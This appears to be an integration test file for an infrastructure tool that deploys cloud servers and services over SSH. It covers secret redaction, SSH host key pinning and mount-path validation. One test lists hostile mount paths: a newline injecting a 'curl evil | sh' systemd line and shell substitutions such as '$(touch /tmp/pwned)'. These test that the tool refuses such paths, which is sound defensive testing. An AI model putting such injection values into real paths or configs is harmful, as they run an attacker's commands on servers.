      // The volume exists and is attached here, but the API answers no device_path / mount_path.
      const base = yield* deploy(false);
      here.mock.update("cloud", "volume", base.volume.id, { device_path: null, mount_path: null });
      const started = Date.now();
      const error = yield* deploy(true).pipe(Effect.flip);
      expect(error._tag).toEqual("MountVolumeError");
      const mountError = error as unknown as BetterStack.Cloud.MountVolumeError;
      expect(mountError.reason).toEqual("device");
      expect(mountError.message).toContain("neither its devicePath nor a mountPath");
      // Bounded by the device budget, not the 20-minute attach budget.
      expect(Date.now() - started).toBeLessThan(15_000);
      // Nothing was mounted.
      expect(commandsOn(base.server.sshHost).some((c) => c.includes("mount -t"))).toBe(false);

      // The server auto-mounted it: a mountPath without a devicePath is enough.
      here.mock.update("cloud", "volume", base.volume.id, { mount_path: "/mnt/volume-dev" });
      const mounted = yield* deploy(true);
      const script = commandsOn(base.server.sshHost).find((c) => c.includes("mount -t"))!;
      expect(script).toContain(`DEV=''`);
      expect(script).toContain(`findmnt -n -o SOURCE '/mnt/volume-dev'`);
      expect(script).toContain(`SRC="UUID=$(blkid`);
      expect(mounted.files?.volumes).toEqual([{ volumeId: base.volume.id, path: "/srv/data" }]);
      yield* stack.destroy();
    }),
  options,
);

/** Every JSON state row of `stack` under `.alchemy/state`, parsed. */
const stateRows = (stackName: string, stage: string) => {
  const dir = join(process.cwd(), ".alchemy", "state", stackName, stage);
  if (!existsSync(dir)) return [];
  return readdirSync(dir)
    .filter((file) => file.endsWith(".json"))
    .map((file) => readFileSync(join(dir, file), "utf8"));
};

/** `text` with every `{"__redacted__": …}` value (the state store's Redacted marker) removed. */
const withoutRedactedMarkers = (text: string) =>
  JSON.stringify(
    JSON.parse(text, (_key, value) =>
      value !== null && typeof value === "object" && "__redacted__" in value ? "<marker>" : value,
    ),
  );

run(
  "secrets: a Redacted env value and a RuntimeContext-bound secret reach only the env file (and state's redacted marker)",
  (stack) =>
    Effect.gen(function* () {
      yield* stack.destroy();
      const PROP = "prop-secret-4f1c9a";
      const BOUND = "bound-secret-7d2e0b";
      const vault = (greeting: string) =>
        Effect.gen(function* () {
          const server = yield* deployServer("VaultBox");
          const service = yield* BetterStack.Cloud.Service(
            "Vault",
            {
              server,
              main: fixture("api.ts"),
              port: 3000,
              env: { GREETING: greeting, API_SECRET: Redacted.make(PROP) },
            },
            // What every binding does (`BetterStackBindings.ts` `Bind`): `runtime.set` a secret.
            Effect.gen(function* () {
              const runtime = yield* CurrentRuntimeContext;
              if (runtime !== undefined) {
                yield* runtime.set("BOUND_SECRET", Output.literal(Redacted.make(BOUND)));
              }
            }),
          );
          return { server, service };
        });
      const deployed = yield* withAddresses(stack.deploy(vault("one")));
      const host = deployed.server.sshHost;
      const envFile = fileOn(host, `${appDirOf(deployed.service.unitName)}/env`);

      // The env file has both (the bound one packed, for the runtime's `get` to unpack).
      expect(envFile).toContain(`API_SECRET="${PROP}"`);
      expect(envFile).toContain("BOUND_SECRET=");
      expect(envFile).toContain(BOUND);
      // (c) attributes: neither.
      const attrs = JSON.stringify(deployed.service);
      expect(attrs).not.toContain(PROP);
      expect(attrs).not.toContain(BOUND);
      // (d) SSH command lines: neither (the env file travels by scp, as bytes).
      for (const command of commandsOn(host)) {
        expect(command).not.toContain(PROP);
        expect(command).not.toContain(BOUND);
      }
      // (a) state: only inside the state store's redacted marker.
      const rows = stateRows(stack.name, stack.stage);
      const serviceRow = rows.find((row) =>
        row.includes('"resourceType": "BetterStack.Cloud.Service"'),
      );
      expect(serviceRow).toBeDefined();
      expect(serviceRow).toContain(PROP);
      expect(serviceRow).toContain(BOUND);
      for (const row of rows) {
        const outside = withoutRedactedMarkers(row);
        expect(outside).not.toContain(PROP);
        expect(outside).not.toContain(BOUND);
      }
      // (b) the detailed plan an `alchemy deploy`/`plan` prints for a change to this Service.
      const plan = yield* stack.plan(vault("two"));
      const printed = formatPlanLines(plan as never, { detailed: true }).join("\n");
      expect(printed).toContain("GREETING");
      expect(printed).not.toContain(PROP);
      expect(printed).not.toContain(BOUND);
      yield* stack.destroy();
    }),
  options,
);

run(
  "host key pinning (finding Y9): every session requires the server's pinned key; a changed key stops the deploy before anything is copied",
  (stack) =>
    Effect.gen(function* () {
      yield* stack.destroy();
      const deploy = (greeting: string) =>
        withAddresses(
          stack.deploy(
            Effect.gen(function* () {
              const server = yield* deployServer("KeyBox");
              const service = yield* BetterStack.Cloud.Service("Keyed", {
                server,
                main: fixture("async-handler.ts"),
                port: 3001,
                env: { GREETING: greeting },
              });
              return { server, service };
            }),
          ),
        );
      const first = yield* deploy("one");
      const host = first.server.sshHost!;
      expect(first.server.hostKeyTrust).toEqual("pinned");
      expect(targets.filter((t) => t.host === host).map((t) => t.hostKey)).toEqual([
        first.server.hostPublicKey,
      ]);

      // The server now presents another key (rebuilt behind our back, or an impostor).
      presented.set(
        host,
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKTuL0S2HntAcPP0bkwM17XWpQq5Wmj1zdOoArNW49KI",
      );
      const scpsBefore = opsOn(host).filter((op) => op.kind === "scp").length;
      const error = yield* Effect.flip(deploy("two"));
      expect(error._tag).toEqual("SshError");
      expect((error as unknown as BetterStack.Cloud.SshError).reason).toEqual("host-key-mismatch");
      // Refused at once (no retries of the SSH wait), and not one byte copied.
      expect(opsOn(host).filter((op) => op.kind === "scp").length).toEqual(scpsBefore);
      presented.set(host, first.server.hostPublicKey!);
      yield* stack.destroy();
    }),
  options,
);

/** The action a plan gives the node at `fqn`. */
const planned = (plan: unknown, fqn: string) =>
  (plan as { resources: Record<string, { action: string } | undefined> }).resources[fqn]?.action;

run(
  "a Service moved to a server created in the same deploy is replaced, not updated (finding Y2)",
  (stack) =>
    Effect.gen(function* () {
      yield* stack.destroy();
      const service = (server: BetterStack.Cloud.Server) =>
        BetterStack.Cloud.Service("Mover", {
          server,
          main: fixture("async-handler.ts"),
          port: 3001,
        });
      const onA = (name: string) =>
        Effect.gen(function* () {
          const a = yield* deployServer("MoverA", { name });
          return { a, service: yield* service(a) };
        });
      const first = yield* withAddresses(stack.deploy(onA(name_("mover-a"))));
      const hostA = first.a.sshHost;
      // A server that is only UPDATED (renamed) keeps its id: the Service is not replaced.
      expect(planned(yield* stack.plan(onA(name_("mover-a-renamed"))), "Mover")).not.toEqual(
        "replace",
      );
      // A server created in this deploy has no id at plan time: the Service is replaced.
      const onB = Effect.gen(function* () {
        const a = yield* deployServer("MoverA", { name: name_("mover-a") });
        const b = yield* deployServer("MoverB");
        return { a, b, service: yield* service(b) };
      });
      expect(planned(yield* stack.plan(onB), "Mover")).toEqual("replace");
      const moved = yield* withAddresses(stack.deploy(onB));
      expect(moved.service.serverId).toEqual(moved.b.id);
      // The old unit is gone from the old server.
      expect(
        commandsOn(hostA).some((c) =>
          c.includes(`disable --now ${first.service.unitName}.service`),
        ),
      ).toBe(true);
      yield* stack.destroy();
    }),
  options,
);

run(
  "a mount path with a newline, a quote, $(…), a space, '..' or no leading slash is refused before anything runs (finding Y10)",
  (stack) =>
    Effect.gen(function* () {
      yield* stack.destroy();
      const base = yield* withAddresses(
        stack.deploy(
          Effect.gen(function* () {
            const server = yield* deployServer("PathBox");
            const volume = yield* BetterStack.Cloud.Volume("PathData", {
              serverId: server.id,
              sizeGb: 10,
              format: "ext4",
            });
            return { server, volume };
          }),
        ),
      );
      here.mock.update("cloud", "volume", base.volume.id, { device_path: "/dev/disk/by-id/x" });
      const host = base.server.sshHost;
      const hostile = [
        "/data\nExecStartPre=/bin/sh -c 'curl evil | sh'",
        "/da'ta",
        "/data$(touch /tmp/pwned)",
        "/data`id`",
        "/my data",
        "/data/../etc",
        "data",
        "/data%n",
      ];
      for (const path of hostile) {
        const before = opsOn(host).length;
        const error = yield* Effect.flip(
          withAddresses(
            stack.deploy(
              Effect.gen(function* () {
                const server = yield* deployServer("PathBox");
                const volume = yield* BetterStack.Cloud.Volume("PathData", {
                  sizeGb: 10,
                  format: "ext4",
                });
                return yield* BetterStack.Cloud.Service(
                  "PathService",
                  { server, main: fixture("async-handler.ts") },
                  Effect.gen(function* () {
                    yield* BetterStack.Cloud.MountVolume(volume, { path });
                  }).pipe(Effect.provide(BetterStack.Cloud.MountVolumeLive)),
                );
              }),
            ),
          ),
        );
        expect({ path, tag: error._tag }).toEqual({ path, tag: "MountPathInvalid" });
        // Refused before SSH: nothing ran on the server.
        expect(opsOn(host).length).toEqual(before);
      }
      yield* stack.destroy();
    }),
  options,
);

run(
  "a remote step that never returns is stopped after its budget with a typed error naming it (finding Y12)",
  (stack) =>
    Effect.gen(function* () {
      yield* stack.destroy();
      const box = yield* withAddresses(stack.deploy(deployServer("HangBox")));
      hangs.add(box.sshHost!);
      const started = Date.now();
      const error = yield* Effect.flip(
        withAddresses(
          stack.deploy(
            Effect.gen(function* () {
              const server = yield* deployServer("HangBox");
              return yield* BetterStack.Cloud.Service("Hung", {
                server,
                main: fixture("async-handler.ts"),
                port: 3001,
              });
            }),
          ),
        ),
      );
      expect(error._tag).toEqual("ServiceStepTimeout");
      expect((error as unknown as BetterStack.Cloud.ServiceStepTimeout).step).toEqual("tools");
      expect((error as { message: string }).message).toContain("'tools'");
      expect(Date.now() - started).toBeLessThan(20_000);
      // Nothing after the stuck step ran.
      expect(opsOn(box.sshHost).some((op) => op.kind === "scp")).toBe(false);
      hangs.delete(box.sshHost!);
      yield* stack.destroy();
    }),
  options,
);
